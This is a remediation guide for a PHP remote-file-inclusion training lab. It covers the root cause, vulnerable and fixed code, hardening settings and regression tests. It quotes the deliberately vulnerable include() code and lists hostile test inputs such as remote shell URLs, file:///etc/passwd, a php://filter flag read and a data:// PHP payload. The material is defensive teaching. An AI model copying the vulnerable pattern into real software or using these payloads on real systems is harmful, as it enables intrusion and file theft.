# Remediation — Aegis Lab 01 · Remote File Inclusion

This document explains the root cause, shows the vulnerable-vs-fixed code, and lists the controls and regression tests that prevent the bug from returning.

---

## 1. Root cause

`public/index.php` accepts a remote URL and passes it directly to `include()`:

```php
} elseif (preg_match('#^https?://#i', $widget) === 1) {
    ob_start();
    include $widget;
    $widgetOutput = (string) ob_get_clean();
}
```

| Failure | Consequence |
|---|---|
| Scheme check treated as trust | Any `http(s)://` host — attacker-controlled or internal — is accepted as a template source |
| `include` used as a "renderer" | Remote content is parsed and **executed** by PHP; the URL is code, not data |
| `allow_url_include=1` (and `allow_url_fopen=1`) | PHP's HTTP wrapper is allowed to feed `include()` from the network |
| Application context leaks into the include | `FLAG_PATH` and other bootstrap constants are available to the remote code; the process's filesystem and network privileges come with it |
| No egress control | The PHP worker can open outbound HTTP connections to arbitrary hosts |

The vulnerability is **not** that the scheme check is missing a blacklist entry. It is that user input controls *which code the interpreter loads*. Even a perfect URL filter would leave the design flaw in place.

---

## 2. Vulnerable vs fixed code

### Vulnerable (`public/index.php`)

```php
$widget = trim((string) ($_GET['widget'] ?? ''));

if ($widget === '') {
    ob_start();
    include __DIR__ . '/widgets/welcome.php';
    $widgetOutput = (string) ob_get_clean();
} elseif (preg_match('#^https?://#i', $widget) === 1) {
    // VULNERABLE: remote URL → include()
    ob_start();
    include $widget;
    $widgetOutput = (string) ob_get_clean();
} else {
    $widgetError = 'Widget source must be an http(s) URL.';
}
```

### Fixed — Option A: server-side allow-list of local templates (recommended)

```php
$widgets = [
    'welcome' => __DIR__ . '/widgets/welcome.php',
];

$slug = (string) ($_GET['widget'] ?? 'welcome');
$template = $widgets[$slug] ?? null;

if ($template === null || !is_file($template)) {
    http_response_code(400);
    $widgetError = 'Unknown widget. Available widgets: welcome.';
} else {
    ob_start();
    include $template;      // path comes exclusively from server-side data
    $widgetOutput = (string) ob_get_clean();
}
```

Why it works:

- Only templates listed in `$widgets` can ever reach `include()`. The file path is built from server-side data only; the request parameter is used as an **array key**, not as part of a path.
- A URL such as `http://attacker/shell.txt` is simply an unknown key and is rejected — **even if `allow_url_include=1` is accidentally left on**. The application-layer fix does not depend on the `php.ini` setting.
- New widgets require a code change and review, so an attacker cannot add one remotely.
- The loader becomes predictable: `/` or `/?widget=welcome` loads the welcome widget; everything else is a clean `400`.

### Fixed — Option B: remote widgets as data (when the feature is genuinely required)

If widgets must come from other teams' servers, fetch them as **untrusted data**, never as PHP code:

```php
$allowedHosts = ['widgets.internal.example'];

$url = (string) ($_GET['widget_url'] ?? '');
$parts = parse_url($url);
$scheme = strtolower((string) ($parts['scheme'] ?? ''));
$host = strtolower((string) ($parts['host'] ?? ''));

if ($scheme !== 'https' || !in_array($host, $allowedHosts, true)) {
    http_response_code(400);
    $widgetError = 'Widget source is not on the allow-listed hosts.';
} else {
    $context = stream_context_create([
        'http' => [
            'timeout' => 3,
            'follow_location' => 0,          // no redirects to other hosts
            'ignore_errors' => false,
        ],
    ]);
    $raw = @file_get_contents($url, false, $context, 0, 65536);   // hard size cap

    try {
        $data = json_decode((string) $raw, true, 8, JSON_THROW_ON_ERROR);
        // Render only known fields, escaped with e(); no include, no eval.
        $widgetOutput = '<div class="widget-remote">'
            . '<h2>' . e((string) ($data['title'] ?? 'Remote widget')) . '</h2>'
            . '<p>' . e((string) ($data['message'] ?? '')) . '</p>'
            . '</div>';
    } catch (JsonException) {
        $widgetError = 'Remote widget returned an invalid payload.';
    }
}
```

Why it works:

- `include`/`require`/`eval` never touch remote content; the HTTP response is parsed as JSON and only rendered as escaped text.
- An origin allow-list plus `https` stops trivial SSRF to internal services and cloud metadata endpoints; pair it with DNS/IP validation if hosts are not fully trusted.
- Timeouts, no redirects, and a hard byte cap limit denial-of-service and redirect abuse.
- Prefer the `curl` extension (with `CURLOPT_PROTOCOLS` restricted to HTTPS, no redirects, timeouts) over `allow_url_fopen` so the stream wrapper can stay disabled. Even with `file_get_contents()`, remote data is never executed.

> **Note:** Fetching user-supplied URLs server-side is also an SSRF risk. Validate the host against an allow-list, resolve and reject private/link-local/metadata IP ranges, and do not follow redirects blindly.

---

## 3. Defence in depth

Even with a correct application fix, apply layered controls:

1. **Never pass request-controlled strings to `include`, `require`, `include_once`, `require_once`, or `eval`.** Use explicit `require`/`include` statements with literal paths, or an allow-list mapping keys to fixed paths.
2. **PHP runtime hardening** (`php.ini`):
   ```ini
   allow_url_include = Off
   allow_url_fopen = Off
   open_basedir = "/app/public:/app/src:/app/storage"
   display_errors = Off
   display_startup_errors = Off
   log_errors = On
   expose_php = Off
   ```
   `allow_url_include=Off` is the PHP default since 5.2 and is deprecated since 7.4 — never enable it. `open_basedir` does not prevent remote includes by itself; it limits which local files a compromised process can read. (In this lab `storage/` must stay readable by the app, which is why code execution exposes the flag regardless of `open_basedir`.)
3. **Use the HTTP client you control.** If outbound requests are needed, use the `curl` extension with an allow-list of hosts, restricted protocols, timeouts, and no automatic redirects — or keep `allow_url_fopen=Off` and fetch only through a dedicated, reviewed service.
4. **Least privilege.** Run the web worker as an unprivileged user (the Dockerfile uses `www-data`), mount the code read-only where possible, and keep secrets in a secrets manager or environment variables rather than files the app can read.
5. **Egress filtering.** Deny outbound traffic from the PHP worker by default and allow only required destinations. This turns a missed include bug into a blocked connection instead of code execution.
6. **Static analysis & review.** Flag any `include`/`require` whose argument is not a literal or an allow-list lookup (e.g., Semgrep, PHPStan, Psalm taint analysis). Grep for `allow_url_include` in deployment configuration and remove it.
7. **WAF / edge rules** can drop `widget=http://`, `widget=https://`, encoded variants, and wrapper schemes, but must never be the only defence.
8. **Logging & alerting.** Log requests where `widget` contains a scheme or wrapper (`http://`, `https://`, `%3A%2F%2F`, `file://`, `php://`, `data://`), PHP include failures, and outbound HTTP from PHP workers.

---

## 4. Regression tests to keep

Add these cases to the automated suite (`tests/e2e.py` already covers the normal render, a non-http(s) rejection, the exploit, and flag rotation):

| Request (against the fixed app) | Expected |
|---|---|
| `GET /` | `200`, welcome widget rendered |
| `GET /?widget=welcome` | `200`, welcome widget rendered |
| `GET /?widget=http://127.0.0.1:9099/shell.txt` | `400`, no `PWNED:`, no `FLAG{` in body |
| `GET /?widget=https://example.com/shell.txt` | `400`, no outbound request made |
| `GET /?widget=HTTP://127.0.0.1:9099/shell.txt` | `400`, no flag |
| `GET /?widget=file:///etc/passwd` | `400`, no `root:` in body |
| `GET /?widget=php://filter/convert.base64-encode/resource=../storage/flag.txt` | `400`, no flag |
| `GET /?widget=data://text/plain,<?php echo 1; ?>` | `400`, no execution |
| `GET /?widget=//127.0.0.1:9099/shell.txt` | `400`, no flag |
| `GET /?widget[]=welcome` (array parameter) | `400`, no warning/TypeError leaking internals |
| Same remote-URL request **with `allow_url_include=1` still enabled** | `400`, no flag — proves the fix lives in the application, not only in `php.ini` |

Also keep the flag-lifecycle assertions:

- `solution/exploit.py --submit` (or the documented manual flow) recovers the current flag and `/submit.php` accepts it.
- After `php scripts/reset.php`, the old flag is rejected and the new flag is accepted.
- `php -l` passes on every source file.

---

## 5. Verification checklist

- [ ] No request parameter reaches `include`, `require`, `include_once`, `require_once`, or `eval` — directly or through a variable path.
- [ ] Widget selection uses a server-side allow-list of local template files.
- [ ] Remote widget content (if any) is fetched as data, validated, and rendered escaped; it never reaches an interpreter.
- [ ] `allow_url_include=Off` and `allow_url_fopen=Off` in production `php.ini`; no `-d allow_url_include=1` in service units, container commands, or CI.
- [ ] `open_basedir`, `display_errors=Off`, `log_errors=On`, and a non-root user are configured.
- [ ] Outbound egress from the PHP worker is restricted to required destinations.
- [ ] Alerts exist for URL schemes in `widget`, PHP include failures, and unexpected outbound HTTP.
- [ ] `php -l` passes on every source file and the E2E suite passes.

---

## 6. References

- CWE-98: Improper Control of Filename for Include/Require Statement in PHP Program ('PHP Remote File Inclusion')
- CWE-829: Inclusion of Functionality from Untrusted Control Sphere
- CWE-918: Server-Side Request Forgery (SSRF) — relevant to Option B
- OWASP Top 10:2021 — A03 Injection, A08 Software and Data Integrity Failures
- OWASP — *File Inclusion* prevention guidance and WSTG file inclusion tests
- PHP Manual — `include`, `allow_url_include`, `allow_url_fopen`, `open_basedir`, stream wrappers
- PHP RFC — *Deprecations for PHP 7.4* (`allow_url_include`)
